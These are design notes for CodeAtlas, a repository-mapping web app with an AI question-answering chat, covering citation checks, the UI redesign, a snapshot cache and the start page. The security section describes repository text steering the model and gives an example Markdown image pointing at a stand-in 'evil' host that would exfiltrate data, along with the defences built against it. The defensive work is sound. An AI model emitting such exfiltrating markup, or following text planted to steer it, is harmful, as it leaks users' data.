- **No key, no form.** Without `GROQ_API_KEY` or `GEMINI_API_KEY` in the environment,
  the page says to put one in `.env` (D-45) instead of offering a box that would
  fail. It never suggests typing a key into a terminal: Windows PowerShell 5.1
  (PSReadLine 2.0) saves every typed line in a plain-text history file. The page's check only tests that a key is present; only the provider reads its
  value, to send it to Groq or Gemini.
- **"All citations are real" is not "the answer is right".** The check proves the file
  and line exist in this snapshot, and the page says exactly that.

### How

Worked example, with a scripted model (from `tests/web/test_web_ask.py`):

1. The form posts `question=How do I install this?` to `/s/demo@.../ask`. The handler
   checks the app is not read-only, a key exists, and the question is 1 to 2,000
   characters; then `Questions.start` makes an id and starts a thread. The browser is
   sent to `/s/demo@.../ask/{id}` (303).
2. The thread opens its own store connection (SQLite connections belong to one thread)
   and calls `ask(..., on_step=question.steps.append)`.
3. Step 1: the model calls `search_docs(query="install")`. The loop runs it, adds the
   record (tool, arguments, result size, result) and calls `on_step`. The next reload
   shows "1 step done" and a row: `search_docs`, `query='install'`, 371 characters.
4. Step 2: the model answers with three citations. The loop checks them:
   `README.md:3` and `lib/util.py:1` exist; `lib/gone.py:4` has no file.
5. The state becomes done. `render_answer` (since Nov 25; `answer_parts` before) formats the text and turns each
   checked citation into a link. Nothing else of the model's becomes HTML.

A snapshot id can hold a space (`Antidote graph-hacks@0ba557abfca8`). The citation
pattern did not allow that, so every citation for such a repository was reported
invalid. `citation_pattern(snapshot_id)` now matches the snapshot's own id as written,
and still finds citations of other snapshots so they can be reported.

### Where

- Tests: `tests/web/test_web_ask.py` (8 tests): an answer with its steps and checked
  citations, escaping, an answer with no citations, a model that cannot be reached, an
  empty and a too-long question, no key, read-only, a form from another website, Two more in `tests/agent/test_loop.py`: `on_step` per step, and a
  snapshot id with a space. No test calls a model or needs a key.
- Not yet tried with a real model: the keys were not set on the machine this was built
  on. That is step 6c.
- Known limits:
  - A citation whose path holds a space is not recognised.
  - Follow-ups (Nov 26): a question remembers the last three answered questions about
    the same snapshot (`Questions._history`, D-64). How and why: "Follow-up questions" in
    `docs/explainers/agent.md`.
  - Questions and index jobs are listed in the order they were asked or started, not by
    the time they were made: on Windows that time moves in steps of 15.6 ms, and the chat
    showed three questions asked within one step in the wrong order (Nov 26).
  - Questions are forgotten when the app stops; Stop is in the chat (Nov 25).
  - While a question runs, the model sees only this snapshot; there is no way to ask
    across repositories.

## The redesign (Nov 25): black and blue, the side navigation, the chat

The owner's asks, after using the app: less text, black with blue buttons, no green; on the
start page only a repository's name and source, with the rest in a small square popup; a new
navigation inside a repository; and Ask as a chat that opens on the right and narrows the page.

### What

- **Start page** (`snapshots.html`): an address box and the list. A row opens its repository;
  its ⓘ opens a 360 by 360 popup with commit, time, files, Open, Index again and Remove, and
  Remove asks once more in a popup of its own (the owner swapped row and popup on Nov 25).
- **Shell** (`base.html`): navigation on the left (Map, Search, Change impact, Coverage), search
  and Ask on top, the chat on the right. Pages explain themselves in a `?` popup or a fold, not
  in paragraphs.
- **Chat** (`chat.html`, `_message.html`, `static/app.js`): the same questions as the Ask page,
  with each step as it happens and a Stop button. It stays open while you move between pages,
  and a citation opens the file next to it.
- **Formatted answers** (`markdown.py`): headings, lists, tables and code, with each checked
  citation as a short link such as `cleaner.py:588`.

### Why

- **Popups without JavaScript.** The browser's own popover (`popover`, `popovertarget`) opens
  and closes them, with Escape for free. Its "light dismiss" closes on a click outside too, but
  **lets that click through** to what is underneath: clicking outside one popup opened another
  repository's. A popover's backdrop cannot stop it (the browser sets `pointer-events: none` on
  it, and no stylesheet may change that). So the popover fills the window and the area around
  its box is a button that hides it (`popup` in `_icons.html`).
- **A little JavaScript, for the chat only.** A panel that keeps its place while it updates
  needs it. `app.js` has no library and turns nothing of the model's into HTML: the server
  renders each message, the script swaps in the ones that changed (so an opened detail stays
  open) and asks again every 1.5 s while an answer is being made. Without JavaScript the Ask
  button is a link to the Ask page, which works as before.
- **The model's answer is untrusted.** It read a repository anyone may have written, which can
  hold text meant to steer it. So `markdown.py` turns off raw HTML, links, images and automatic
  links; only a citation that was checked becomes a link, and this code writes that link. Images
  matter most: `![](https://evil/?q=...)` would send data out as soon as the page drew it.
  Citations are swapped for marks before Markdown runs and for links after, because `a_b.py`
  would otherwise become emphasis.
- **A content security policy on every page** (`SECURITY_HEADERS`): scripts, styles and requests
  only from the app itself. If something slipped past the escaping, it could still not run.
- **Stop works between steps** (`Question.record_step` raises `Stopped`). A request already sent
  to a model is waited for; a finished answer is never thrown away.
- **One theme.** The light theme is gone: the owner asked for black. Amber is kept for warnings
  and red for Remove, the two places a colour carries a meaning.

- **A page and its stylesheet always match.** The first day, the owner saw a window-wide blue cube:
  the new page with the old stylesheet, which the browser had kept (a file without `Cache-Control`
  is kept for a tenth of its age). Now the address of `app.css` and `app.js` holds a hash of the
  content (`asset`), every response says `no-cache` (ask before using a saved copy), and every
  icon carries its size in its tag. Reproduced before the fix, in one browser profile: the old app,
  then the new one at the same address.
  A running app also keeps the pages it started with: the owner's had been updated while it ran,
  and drew new pages with old code, so its chat address did not exist.

### How it was checked

A real browser (headless Edge) driven against the app with a scripted model: the popup measures
360 by 360 and sits in the centre; the page narrows from 1228 to 828 pixels when the chat opens;
an answer holding `<script>` shows it as text and adds no script tag; a citation opens the file
with the chat still open; Stop ends a question; nothing overflows at 390 pixels wide; no script
error and no policy violation.

### Where

- Tests: `tests/web/test_web_markdown.py` (formatting; eight ways an answer could carry HTML, a
  link or an image; citations), and in `test_web_ask.py` the chat panel, its refusals, Stop, and
  the policy on every page.
- New dependency: `markdown-it-py` in the `web` extra (D-61, the owner's choice).
- Known limits: each question is answered on its own, so a follow-up does not know the question
  before it; Stop does not cut a wait for a rate limit short.

## The snapshot cache (Dec 3, D-65)

Module: `web/cache.py`, class `SnapshotCache`. Tests: `tests/web/test_web_cache.py` (9).

**What.** The snapshots the pages read from memory, kept within a budget counted in
edges (`[web] cache_edges` in `codeatlas.toml`, default 300,000). Past the budget the
snapshot used least recently is dropped; its next visit reads it again from the store.

**Why.** Until Dec 3 the app kept every snapshot it had opened for the life of the
server, in a plain dictionary behind one lock. Two problems, both measured:

- Memory only grew. cli held about 100 MB, and 160 MB once the impact page had built its
  graph. A server that showed ten such repositories would need well over a gigabyte.
- The one lock was held while a snapshot loaded, so every page of every other repository
  waited too: 2.7 s behind cli.

Why edges, not "the last N snapshots" (the owner's choice): snapshots differ a thousand
times in size (itsdangerous 951 edges, cli 81,365), so a count of snapshots says little
about memory. Memory measured with `tracemalloc` was about 1.2 KB per edge on all three
local snapshots, and the edge count is known for free.

**How**, with a budget of 100 and three snapshots of 40 edges each:

1. `get("a")`: not cached. The cache takes a lock for `a` only, then calls the loader
   with no shared lock held, so a request for another snapshot goes ahead meanwhile.
   A second request for `a` waits on `a`'s lock and then finds it loaded: one load.
2. `get("b")`: 80 edges, within the budget.
3. `get("a")` again: found; `move_to_end` marks it as the newest use.
4. `get("c")`: 120 > 100, so the oldest use, `b`, is dropped. Left: `a`, `c`.
5. The impact page builds `c`'s graph, which makes `c` heavier; it calls `cache.trim()`,
   which drops older snapshots until the budget holds again.

Two rules at the edges: the snapshot just asked for is never dropped (a snapshot larger
than the whole budget is served, alone), and a load that fails (a made-up address)
leaves nothing behind, or every address a crawler tried would stay in memory.

**Where it was checked.** On the owner's database with a budget of 100,000 edges:
cli 4.2 s (first load), logfire 2.1 s (cli dropped: 122,437 edges is over the budget),
itsdangerous 0.05 s, logfire again 0.01 s (cached), cli again 2.1 s (read again).

**Known limits.** The weight is an estimate: a snapshot with long docstrings or many raw
calls costs more per edge. The coverage overview kept on a snapshot is dropped with it
and rebuilt on the next visit. One snapshot is still read whole; B4 (query the store per
page) would remove that.

## The start page (Dec 3)

Module: `web/home.py` (`repo_card`, `display_name`, `EXAMPLES`), template `snapshots.html`.
Tests: `tests/web/test_web_home.py` (6), plus the escaping test in `test_web_app.py`,
which renders this page with a repository named `b<img src=x>`.

**What.** A pitch in one line and one sentence, the index form, three example
repositories to index with one click, three short points on what makes the map different,
and one card per stored snapshot: `owner/repo`, host, commit, date, a thin bar of files
by tier (the same colours as the coverage page), files, connections, languages, and the
three main code languages.

**Why.** The page was a form and a list of names and URLs, which tells a newcomer
nothing about what CodeAtlas does or about each repository. The owner chose the landing
page from four UI options (Dec 3).

**How**, for the card of `https://gitlab.com/gitlab-org/cli`:

1. `display_name` reads the source URL with `parse_repo_url`: `gitlab-org/cli` on
   `gitlab.com`. The snapshot id holds only the name (`cli@fbc1dae20221`), so without
   this two repositories called `cli` would look the same.
2. `repo_card` reads the saved index report (one small JSON file), never the store, so
   the page stays fast with many large snapshots. `by_language` is sorted code first,
   then by file count: `go`, `bash`, `javascript`, ahead of `markdown` with more files.
3. `by_tier` gives the bar: structural 1,245, text 604, deep 4. A tier with no files
   gets no segment.
4. Without a saved report (indexed by an older version), the card shows only the name
   and date.

The examples are small forms that post the URL to `/index`, so they work without a
script. They are click (2.9 s to index in the suite), cobra (1.1 s) and gson (3.6 s), each
with under 40% of calls left without an edge. In read-only mode neither the form nor the
examples are shown.

**Known limits.** The points promise what the code does today; if the public mode
(D-66) is built, the "or a folder" in the placeholder must go. Checked in Edge at 1,440
and 496 pixels (the narrowest headless Edge draws).
